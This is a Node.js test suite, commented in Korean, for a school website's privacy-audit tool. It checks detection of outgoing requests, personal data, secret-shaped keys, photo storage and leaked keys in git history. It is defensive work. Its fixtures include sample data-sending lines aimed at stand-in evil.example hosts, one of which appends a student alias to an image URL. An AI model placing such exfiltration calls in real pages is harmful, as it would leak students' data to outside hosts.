// 개인정보 감사 도구 시험: node tools/privacy-audit/test/audit.test.mjs
// 규칙마다 「걸려야 하는 예」와 「통과해야 하는 예」를 둬요. 전화번호·이름·키는 모두 가짜 예시예요.
// (이 폴더는 rules.json scan.skipPaths 에 있어서 점검 대상이 아니에요. 비밀 꼴은 일부러 이어 붙여 만들어요.)
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import * as A from '../audit.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const rules = A.loadRules(path.join(HERE, '..', 'rules.json'));
let pass = 0, fail = 0;
const ok = (c, m) => { if (c) pass++; else { fail++; console.log('✗ ' + m); } };
const run = (file, text) => A.auditText(file, text, rules, { allowed: new Map() });
const has = (r, rule, sev) => r.findings.some((f) => f.rule === rule && (!sev || f.sev === sev));
const none = (r, rule) => !r.findings.some((f) => f.rule === rule);
const sevs = (r) => r.findings.map((f) => f.rule + ':' + f.sev).join(',');

// ── 도우미 ──
ok(A.globMatch('special/**', 'special/js/app.js'), 'glob ** 폴더');
ok(A.globMatch('**/test/**', 'test/a.js') && A.globMatch('**/test/**', 'weather/test/x/a.js'), 'glob **/ 맨 앞·중간');
ok(!A.globMatch('weather/js/*.js', 'weather/js/api/a.js'), 'glob * 는 / 를 안 넘어요');
ok(A.codeLines('// fetch("https://a.b")\nvar a=1; // fetch("x")\n/* fetch(1)\n fetch(2) */ x', 'a.js').every((l) => !/fetch/.test(l)), '주석 속 fetch 는 코드가 아니에요');
ok(/^\d?\*+/.test(A.mask('010-9876-5432', 'phone').replace(/-/g, '')) || !/9876/.test(A.mask('010-9876-5432', 'phone')), '전화번호는 가려서 보여요');

// ── 1. 네트워크 ──
let r = run('newpage/a.js', 'fetch("https://evil.example/x").then(r=>r.json());');
ok(has(r, 'N-fetch', '중간'), '허용 목록에 없는 fetch 는 걸려요');
r = run('newpage/a.js', 'fetch("https://open.neis.go.kr/hub/hisTimetable?x=1").then(r=>r.json());');
ok(none(r, 'N-fetch') && none(r, 'N-send'), '나이스(허용) fetch 는 통과');
r = run('newpage/a.js', 'fetch("data/a.json", {cache:"no-cache"})');
ok(r.findings.length === 0, '같은 사이트 json 읽기는 통과');
r = run('newpage/a.js', 'fetch(u, {method:"POST", body: JSON.stringify({a:1})});');
ok(has(r, 'N-send', '중간'), 'allowedSenders 밖의 POST 는 걸려요');
r = run('weather/js/class-stats-sync.js', 'fetch(u, {method:"POST", body: JSON.stringify({action:"x", days: d})});');
ok(none(r, 'N-send') && r.senders.length === 1, '허용된 보내기(통계)는 통과하고 목록에 남아요');
r = run('weather/js/class-stats-sync.js', 'fetch(u, {method:"POST",\n body: JSON.stringify({action:"x", nickname: s.alias})});');
ok(r.findings.some((f) => f.sev === '높음' && /학생 정보 변수/.test(f.title)), '허용 파일이어도 별칭이 요청 근처에 섞이면 높음');
r = run('newpage/a.js', 'navigator.sendBeacon("/x", JSON.stringify(photo));');
ok(has(r, 'N-beacon') || has(r, 'N-send'), 'sendBeacon 은 걸려요');
r = run('newpage/a.js', 'var w = new WebSocket("wss://evil.example/s");');
ok(has(r, 'N-ws', '중간'), 'WebSocket 은 걸려요');
r = run('newpage/a.js', 'var x = new XMLHttpRequest(); x.open("POST", "https://evil.example/y");');
ok(has(r, 'N-xhr'), 'XMLHttpRequest 는 걸려요');
r = run('newpage/a.js', 'navigator.share({files:[f]});');
ok(has(r, 'N-share', '중간'), 'navigator.share 는 걸려요');
r = run('hangul/js/app.js', 'navigator.share({files:[f]});');
ok(has(r, 'N-share', '참고'), '허용된 share 는 참고로 내려가요');
r = run('newpage/a.html', '<a href="mailto:a@example.com">보내기</a>');
ok(has(r, 'N-mailto'), 'mailto 는 걸려요');
r = run('newpage/a.html', '<iframe src="https://evil.example/e"></iframe>');
ok(has(r, 'N-iframe', '중간'), '허용 밖 iframe 은 걸려요');
r = run('newpage/a.html', '<iframe src="https://www.youtube-nocookie.com/embed/abc"></iframe>');
ok(none(r, 'N-iframe'), '유튜브 nocookie iframe 은 통과');
r = run('newpage/a.html', '<form action="https://evil.example/f" method="post"><input></form>');
ok(has(r, 'N-form'), 'action 있는 form 은 걸려요');
r = run('newpage/a.html', '<form method="dialog"><button>확인</button></form>');
ok(none(r, 'N-form'), 'method=dialog form 은 통과');
r = run('newpage/a.html', '<script src="https://cdn.evil.example/x.js"></script>');
ok(has(r, 'N-load', '중간'), '허용 밖 script src 는 걸려요');
r = run('newpage/a.html', '<link href="https://fonts.googleapis.com/css2?family=Gowun+Dodum" rel="stylesheet">');
ok(none(r, 'N-load'), '구글 글꼴 link 는 통과');
r = run('newpage/a.js', 'const m = await import("https://cdn.evil.example/m.js");');
ok(has(r, 'N-importext'), '외부 import() 는 걸려요');
r = run('newpage/a.js', 'var im = new Image(); im.src = "https://evil.example/p.gif?d=" + alias;');
ok(has(r, 'N-load'), 'Image().src 외부 주소는 걸려요');
r = run('newpage/a.js', 'var U = "https://script.google.com/macros/s/AKfycbFAKE/exec";');
ok(has(r, 'N-hostpath', '중간'), '프로필 밖에 적힌 Apps Script 주소는 걸려요');
r = run('weather/schools/x.json', '{"u":"https://script.google.com/macros/s/AKfycbFAKE/exec"}');
ok(none(r, 'N-hostpath'), '프로필 안 Apps Script 주소는 통과');
r = run('special/js/app.js', 'const r = await fetch("a.json");');
ok(r.findings.some((f) => f.sev === '중간' && /서버로 보내지 않기로/.test(f.title)), '특수학급 폴더의 fetch 는 걸려요');
r = run('special/js/app.js', 'navigator.sendBeacon("/x", JSON.stringify(S));');
ok(r.findings.some((f) => f.sev === '높음'), '특수학급 폴더의 보내기는 높음');
r = run('special/js/app.js', 'const a = 1; // fetch 는 쓰지 않아요\nlocalStorage.setItem("k", "v");');
ok(r.findings.length === 0, '특수학급 폴더의 깨끗한 코드는 통과');
r = run('weather/test/x/a.test.js', 'fetch("https://evil.example/x")');
ok(r.findings.length === 0, '시험 코드의 네트워크 모양은 건너뛰어요');

// ── 2. 개인정보·비밀 ──
r = run('docs/a.md', '문의 010-9876-5432 로 연락');
ok(has(r, 'P-phone', '중간') && !/9876/.test(r.findings[0].snippet), '전화번호 꼴은 걸리고 값은 가려져요');
r = run('docs/a.md', '예시: 010-0000-0000 / 010-1234-5678');
ok(none(r, 'P-phone'), '명백히 가짜인 번호는 통과');
r = run('docs/a.md', '대표 02-345-6789');
ok(has(r, 'P-phone'), '지역번호 전화도 걸려요');
r = run('docs/a.md', '값 000101-3000000 입니다');
ok(has(r, 'P-rrn', '높음'), '주민등록번호 꼴은 높음');
r = run('docs/a.md', '주소 https://example.org/detail/4010071745586');
ok(none(r, 'P-rrn'), '주소 속 긴 숫자는 주민번호가 아니에요');
r = run('docs/a.md', '연락 gildong.test@gmail.com');
ok(has(r, 'P-email') && !/gildong/.test(r.findings[0].snippet), '이메일은 걸리고 가려져요');
r = run('docs/a.md', '예시 a@example.com');
ok(none(r, 'P-email'), '예시 도메인 이메일은 통과');
r = run('docs/a.md', '박민수 학생이 왔어요');
ok(has(r, 'P-name'), '「이름 학생」 꼴은 걸려요');
r = run('docs/a.md', '이름: 최영희');
ok(has(r, 'P-name'), '「이름:」 뒤 한글 이름은 걸려요');
r = run('docs/a.md', '홍길동 학생 · 나쁜 학생 · 학생 추가 · 정문 선생님 · 이름 고치기');
ok(none(r, 'P-name'), '가짜 이름·일반 낱말은 통과');
const AIZA = 'AIza' + 'x'.repeat(35);
r = run('a.js', 'var k = "' + AIZA + '";');
ok(has(r, 'P-secret', '높음') && !r.findings[0].snippet.includes(AIZA), '구글 키 꼴은 높음, 값은 가려져요');
r = run('a.js', 'var t = "' + 'ghp' + '_' + 'a'.repeat(36) + '";');
ok(has(r, 'P-secret', '높음'), 'GitHub 토큰 꼴은 높음');
r = run('a.js', 'var t = "' + 'sk' + '-' + 'b'.repeat(30) + '";');
ok(has(r, 'P-secret', '높음'), 'sk- 키 꼴은 높음');
r = run('a.js', 'var x = "-----BEGIN ' + 'PRIVATE KEY-----";');
ok(has(r, 'P-secret', '높음'), '개인 키 머리말은 높음');
r = run('a.js', 'var cfg = { password: "abcd1234efgh" };');
ok(has(r, 'P-secret', '높음'), '이름=값 비밀번호 대입은 높음');
r = run('a.js', 'var cfg = { password: "xxxxxxxx", token: someVar };');
ok(none(r, 'P-secret'), '자리표시자·변수 대입은 통과');
r = run('.env', 'A=1');
ok(has(r, 'P-secretfile', '높음'), '.env 파일은 높음');
r = run('docs/readme.md', '평범한 글');
ok(r.findings.length === 0, '평범한 글은 통과');

// ── 3. 사진·저장 ──
r = run('special/js/app.js', 'const rd = new FileReader(); rd.readAsDataURL(file);');
ok(has(r, 'S-filereader', '높음'), '특수학급의 FileReader 는 높음');
r = run('special/js/app.js', 'localStorage.setItem("jm.photo." + id, dataUrl);');
ok(has(r, 'S-store-photo', '높음'), '특수학급의 사진 저장은 높음');
r = run('special/js/app.js', 'const u = URL.createObjectURL(new Blob([text], { type: \'application/json\' }));');
ok(r.findings.length === 0, 'JSON 내려받기 Blob 은 통과');
r = run('special/js/app.js', "f.type = 'file'; f.accept = '.json,application/json';");
ok(r.findings.length === 0, 'JSON 파일 고르기는 통과');
r = run('newpage/a.js', 'canvas.toDataURL("image/png");');
ok(has(r, 'S-todataurl', '중간'), '특수학급 밖의 toDataURL 은 중간');
r = run('newpage/a.js', 'localStorage.setItem("img", photoData);');
ok(has(r, 'S-store-photo', '중간'), '사진 저장 코드는 중간');
r = run('hangul/js/app.js', 'const db = indexedDB.open("jm", 1);');
ok(has(r, 'S-idb', '참고'), '허용된 폴더(글자 짝꿍)의 IndexedDB 는 참고로 내려가요');
r = run('calendar/js/ppt.js', 'canvas.toDataURL("image/png");');
ok(none(r, 'S-todataurl'), '허용 목록(달력 PPT)의 toDataURL 은 통과');
r = run('hub/sw.js', 'var CORE = ["special/index.html"];');
ok(has(r, 'S-sw', '중간'), '서비스워커에 special 이 있으면 걸려요');
r = run('sw.js', 'var CORE = ["index.html"];');
ok(has(r, 'S-sw-scope', '중간'), '저장소 맨 위 서비스워커는 범위 경고');
r = run('weather/sw.js', 'var CORE = ["index.html"];');
ok(none(r, 'S-sw') && none(r, 'S-sw-scope'), 'weather/ 범위 서비스워커는 통과');

// ── 4. 프로필 · 5. 기록 · 사진 폴더 · 진입 화면 (임시 폴더) ──
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'privaudit-'));
const W = (rel, text) => { const p = path.join(tmp, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, text); };
const prof = (id, servers, extra) => JSON.stringify(Object.assign({ id, servers, msgboxSchool: id }, extra || {}));
const SRV = 'https://script.google.com/macros/s/AKfycbFAKE0001/exec';
W('weather/schools/jeongmun.json', prof('jeongmun', { msgApiUrl: SRV, statsUrl: SRV + '' }));
W('weather/schools/baebong.json', prof('baebong', { msgApiUrl: SRV, statsUrl: SRV }));
let pf = A.auditProfiles(tmp, rules, []);
ok(pf.some((f) => f.rule === 'PF-shared-server' && f.sev === '중간'), '두 학교가 같은 서버 주소를 쓰면 중간');
W('weather/schools/baebong.json', prof('baebong', { msgApiUrl: 'https://script.google.com/macros/s/AKfycbFAKE0002/exec', statsUrl: '' }));
W('weather/schools/jeongmun.json', prof('jeongmun', { msgApiUrl: SRV }));
pf = A.auditProfiles(tmp, rules, []);
ok(!pf.some((f) => f.rule === 'PF-shared-server'), '서버 주소가 서로 다르면 통과');
W('weather/schools/baebong.json', prof('baebong', { msgApiUrl: 'https://evil.example/x' }));
pf = A.auditProfiles(tmp, rules, []);
ok(pf.some((f) => f.rule === 'PF-server-odd'), '프로필 서버가 허용 목록 밖이면 걸려요');
W('weather/schools/baebong.json', prof('baebong', { msgApiUrl: '' }, { apiKey: 'zzz' }));
pf = A.auditProfiles(tmp, rules, []);
ok(pf.some((f) => f.rule === 'PF-key' && f.sev === '높음'), '프로필에 apiKey 칸이 있으면 높음');

// 진입 화면이 보내기 파일을 불러오면 높음
W('special/index.html', '<script src="../weather/js/class-stats-sync.js"></script><script type="module" src="js/app.js"></script>');
W('special/js/app.js', 'import "./core.js";');
W('special/js/core.js', 'export const a = 1;');
W('weather/js/class-stats-sync.js', 'fetch(u,{method:"POST",body:"x"});');
const reach = A.reachable(tmp, 'special/index.html');
ok(reach.includes('weather/js/class-stats-sync.js') && reach.includes('special/js/core.js'), '진입 화면이 불러오는 파일을 따라가요');
const res = A.runAudit(tmp, rules, {});
ok(res.findings.some((f) => f.rule === 'N-entry-forbidden' && f.sev === '높음'), '특수학급이 통계 전송 파일을 불러오면 높음');

// 사진 폴더: 카메라 EXIF 흔적
const jpg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe1, 0x00, 0x20]), Buffer.from('Exif\0\0SAMSUNG GPS'), Buffer.alloc(100)]);
fs.mkdirSync(path.join(tmp, 'photos'), { recursive: true });
fs.writeFileSync(path.join(tmp, 'photos', 'a.jpg'), jpg);
fs.writeFileSync(path.join(tmp, 'photos', 'b.png'), Buffer.alloc(50));
let pfo = A.auditPhotoFolders(tmp, rules);
ok(pfo.length === 1 && pfo[0].sev === '중간' && pfo[0].human, '카메라 흔적이 있는 사진 폴더는 중간·사람 확인');
fs.rmSync(path.join(tmp, 'photos', 'a.jpg'));
pfo = A.auditPhotoFolders(tmp, rules);
ok(pfo.length === 1 && pfo[0].sev === '참고', '사진 폴더는 최소 참고(사람 확인 필요)');

// 커밋 기록
const g = (...a) => execFileSync('git', ['-C', tmp, '-c', 'user.email=t@example.com', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...a], { stdio: 'ignore' });
g('init', '-q');
W('conf.js', 'var k = "' + AIZA + '";');
g('add', 'conf.js'); g('commit', '-q', '-m', 'add');
fs.rmSync(path.join(tmp, 'conf.js')); g('add', '-A'); g('commit', '-q', '-m', 'rm');
const hist = A.auditHistory(tmp, rules);
ok(hist.some((f) => f.rule === 'H-secret' && f.file === 'conf.js' && !/AIza/.test(JSON.stringify(f))), '지워진 키도 커밋 기록에서 찾고 값은 안 보여요');
fs.rmSync(tmp, { recursive: true, force: true });

// ── 규칙 파일 점검 ──
for (const sec of ['pii', 'network', 'storage', 'profiles', 'allowedHosts', 'history', 'photoFolders']) ok(rules[sec], 'rules.json 에 ' + sec + ' 칸이 있어요');
const reasonless = (rules.allowedHosts.hosts || []).filter((h) => !h.이유);
ok(reasonless.length === 0, '허용 주소에는 모두 이유가 적혀 있어요');
ok((rules.network.allowedSenders || []).every((s) => s.이유), '허용 보내기에는 모두 이유가 적혀 있어요');
ok([].concat(rules.storage.allow, rules.network.allowedDynamicFetch, rules.network.allowedIframes, rules.network.noSendPaths, rules.storage.banPaths).every((x) => x.이유), '그 밖의 허용·금지 칸에도 모두 이유가 적혀 있어요');
ok(Object.keys(rules.schools).filter((k) => !k.startsWith('_')).length >= 2, '학교 설정이 있어요');
// 현재 저장소를 한 번 돌려도 오류 없이 끝나야 해요(결과는 저장소 상태에 따라 달라서 값은 보지 않아요).
const real = A.runAudit(path.join(HERE, '..', '..', '..'), rules, {});
ok(Array.isArray(real.findings) && real.scanned > 100, '현재 저장소 점검이 끝까지 돌아요');
ok(A.grade(real.findings, 'baebong').label.length > 0, '학교별 판정이 나와요');

console.log(fail ? `\n실패 ${fail}개 · 통과 ${pass}개` : `통과 ${pass}개`);
process.exit(fail ? 1 : 0);
